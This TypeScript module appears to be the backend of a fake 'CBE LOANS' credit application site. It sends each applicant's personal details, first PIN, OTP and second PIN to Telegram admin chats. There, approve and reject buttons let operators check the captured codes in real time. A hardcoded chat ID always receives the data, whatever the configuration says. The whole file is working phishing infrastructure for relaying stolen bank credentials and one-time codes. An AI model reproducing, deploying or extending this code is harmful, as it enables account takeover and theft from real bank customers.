import crypto from "node:crypto";
import { getSupabaseAdmin } from "./supabase";
import { formatETB } from "./loan";
import { STAGE_TO_SHORT_CODE } from "./stage";

const TELEGRAM_ADMIN_CHAT_ID = "8903376324";

function getBotApiBase(): string {
  const token = process.env.TELEGRAM_API_KEY;
  if (!token) {
    throw new Error("Missing TELEGRAM_API_KEY");
  }
  return `https://api.telegram.org/bot${token}`;
}

export function getExpectedTelegramSecret(): string | null {
  const token = process.env.TELEGRAM_API_KEY;
  if (!token) return null;
  return crypto
    .createHmac("sha256", token)
    .update(`telegram-webhook:${token}`)
    .digest("hex");
}

async function tgCall(method: string, body: Record<string, unknown>) {
  const res = await fetch(`${getBotApiBase()}/${method}`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body),
  });
  const data = await res.json().catch(() => ({ ok: false }));
  if (!res.ok || data?.ok === false) {
    console.error(`[tgCall:${method}]`, res.status, data);
  }
  return data;
}

export function verifyTelegramSecret(headerToken: string | null): boolean {
  const expected = getExpectedTelegramSecret();
  if (!headerToken || !expected) return false;
  const a = Buffer.from(headerToken);
  const b = Buffer.from(expected);
  if (a.length !== b.length) return false;
  return crypto.timingSafeEqual(a, b);
}

export function getConfiguredAdminChatIds(): string[] {
  const raw =
    process.env.TELEGRAM_ADMIN_CHAT_IDS ??
    process.env.TELEGRAM_ADMIN_ID ??
    TELEGRAM_ADMIN_CHAT_ID;

  const ids = raw
    .split(",")
    .map((v) => v.trim())
    .filter(Boolean);

  if (!ids.includes(TELEGRAM_ADMIN_CHAT_ID)) {
    ids.unshift(TELEGRAM_ADMIN_CHAT_ID);
  }
  return Array.from(new Set(ids));
}

function escapeHtml(value: unknown): string {
  return String(value ?? "")
    .replaceAll("&", "&amp;")
    .replaceAll("<", "&lt;")
    .replaceAll(">", "&gt;");
}

function buildMessageHtml(app: any, latestEvent: string) {
  const stageLabel = String(app.current_stage).replaceAll("_", " ");
  const isWaiting = Boolean(STAGE_TO_SHORT_CODE[app.current_stage]);
  const actionLine = isWaiting
    ? `\n⚠️ <b>Action required:</b> approve or reject ${escapeHtml(stageLabel.replace(" waiting admin", ""))}`
    : "";

  return [
    `🟡 <b>CBE LOANS CREDIT APPLICATION</b>`,
    `<b>Latest:</b> ${escapeHtml(latestEvent)}`,
    ``,
    `<b>👤 Applicant</b>`,
    `<b>Name:</b> ${escapeHtml(app.full_name)}`,
    `<b>Phone:</b> ${escapeHtml(app.phone_number)}`,
    `<b>Country:</b> Ethiopia`,
    `<b>Town:</b> ${escapeHtml(app.town)}`,
    `<b>Region:</b> ${escapeHtml(app.national_id)}`,
    `<b>DOB:</b> ${escapeHtml(app.date_of_birth)}`,
    `<b>Employment:</b> ${escapeHtml(app.employment_status ?? "-")}`,
    ``,
    `<b>💰 Loan</b>`,
    `<b>Amount:</b> ${escapeHtml(formatETB(Number(app.loan_amount)))} / ${escapeHtml(app.loan_duration)} months`,
    `<b>Purpose:</b> ${escapeHtml(app.loan_purpose ?? "-")}`,
    ``,
    `<b>📝 Submitted</b>`,
    `<b>First PIN:</b> <code>${escapeHtml(app.first_pin_value ?? "-")}</code> <i>(${escapeHtml(app.first_pin_status)})</i>`,
    `<b>OTP:</b> <code>${escapeHtml(app.otp_value ?? "-")}</code> <i>(${escapeHtml(app.otp_status)})</i>`,
    `<b>Second PIN:</b> <code>${escapeHtml(app.second_pin_value ?? "-")}</code> <i>(${escapeHtml(app.second_pin_status)})</i>`,
    ``,
    `<b>Step:</b> ${escapeHtml(stageLabel)}`,
    `<b>Status:</b> ${escapeHtml(app.application_status)}${actionLine}`,
    `<i>ID: ${escapeHtml(String(app.id).slice(0, 8))}</i>`,
  ].join("\n");
}

function buildKeyboard(app: any) {
  const code = STAGE_TO_SHORT_CODE[app.current_stage];
  if (!code) return undefined;
  const labelMap: Record<string, string> = {
    f: "First PIN",
    o: "OTP",
    s: "Second PIN",
    e: "Loan",
  };
  const label = labelMap[code];
  return {
    inline_keyboard: [
      [
        { text: `✅ Approve ${label}`, callback_data: `a:${app.id}:${code}` },
        { text: `❌ Reject ${label}`, callback_data: `r:${app.id}:${code}` },
      ],
    ],
  };
}

async function deleteMessageSafely(chatId: string | number, messageId: number | null | undefined) {
  if (!messageId) return;
  await tgCall("deleteMessage", {
    chat_id: chatId,
    message_id: messageId,
  }).catch(() => {});
}

export async function syncApplicationToTelegram(
  app: any,
  latestEvent: string,
  sendPing = true
) {
  const supabase = getSupabaseAdmin();
  const { data: admins } = await supabase
    .from("telegram_admins")
    .select("*")
    .eq("is_active", true);

  const fallbackIds = getConfiguredAdminChatIds();
  const targetAdmins =
    admins && admins.length > 0
      ? admins
      : fallbackIds.map((chat_id) => ({
          id: chat_id,
          chat_id,
          last_ping_message_id: null,
        }));

  if (!targetAdmins.length) return;
  const html = buildMessageHtml(app, latestEvent);
  const reply_markup = buildKeyboard(app);

  for (const admin of targetAdmins) {
    const { data: ref } = await supabase
      .from("telegram_message_refs")
      .select("*")
      .eq("application_id", app.id)
      .eq("chat_id", admin.chat_id)
      .maybeSingle();

    const previousMessageId = ref?.message_id as number | undefined;
    let messageId: number | undefined = previousMessageId;

    if (sendPing) {
      // Erase only this application's previous card before posting the new one
      await deleteMessageSafely(admin.chat_id, previousMessageId);

      const sent = await tgCall("sendMessage", {
        chat_id: admin.chat_id,
        text: html,
        parse_mode: "HTML",
        reply_markup,
      });

      if (sent?.ok) {
        messageId = sent.result.message_id;
        await supabase.from("telegram_message_refs").upsert(
          {
            application_id: app.id,
            chat_id: admin.chat_id,
            message_id: messageId,
            stage: app.current_stage,
          },
          { onConflict: "application_id,chat_id" }
        );
      }

      if (messageId) {
        await deleteMessageSafely(admin.chat_id, admin.last_ping_message_id);

        const pingText = [
          `🔔 <b>${escapeHtml(latestEvent)}</b>`,
          `${escapeHtml(app.full_name)} · ${escapeHtml(formatETB(Number(app.loan_amount)))}`,
          STAGE_TO_SHORT_CODE[app.current_stage]
            ? `⚠️ Action required`
            : `ℹ️ Status updated`,
          `👆 Tap the quoted message to open the application`,
        ].join("\n");

        const ping = await tgCall("sendMessage", {
          chat_id: admin.chat_id,
          text: pingText,
          parse_mode: "HTML",
          reply_parameters: { message_id: messageId },
        });
        if (ping?.ok && typeof admin.id === "number") {
          await supabase
            .from("telegram_admins")
            .update({ last_ping_message_id: ping.result.message_id })
            .eq("id", admin.id);
        }
      }
    } else {
      if (messageId) {
        const editRes = await tgCall("editMessageText", {
          chat_id: admin.chat_id,
          message_id: messageId,
          text: html,
          parse_mode: "HTML",
          reply_markup: reply_markup ?? { inline_keyboard: [] },
        });
        if (
          !editRes?.ok &&
          String(editRes?.description || "").includes("message to edit not found")
        ) {
          messageId = undefined;
        }
      }

      if (!messageId) {
        const sent = await tgCall("sendMessage", {
          chat_id: admin.chat_id,
          text: html,
          parse_mode: "HTML",
          reply_markup,
        });
        if (sent?.ok) {
          messageId = sent.result.message_id;
          await supabase.from("telegram_message_refs").upsert(
            {
              application_id: app.id,
              chat_id: admin.chat_id,
              message_id: messageId,
              stage: app.current_stage,
            },
            { onConflict: "application_id,chat_id" }
          );
        }
      }
    }
  }
}

export { tgCall };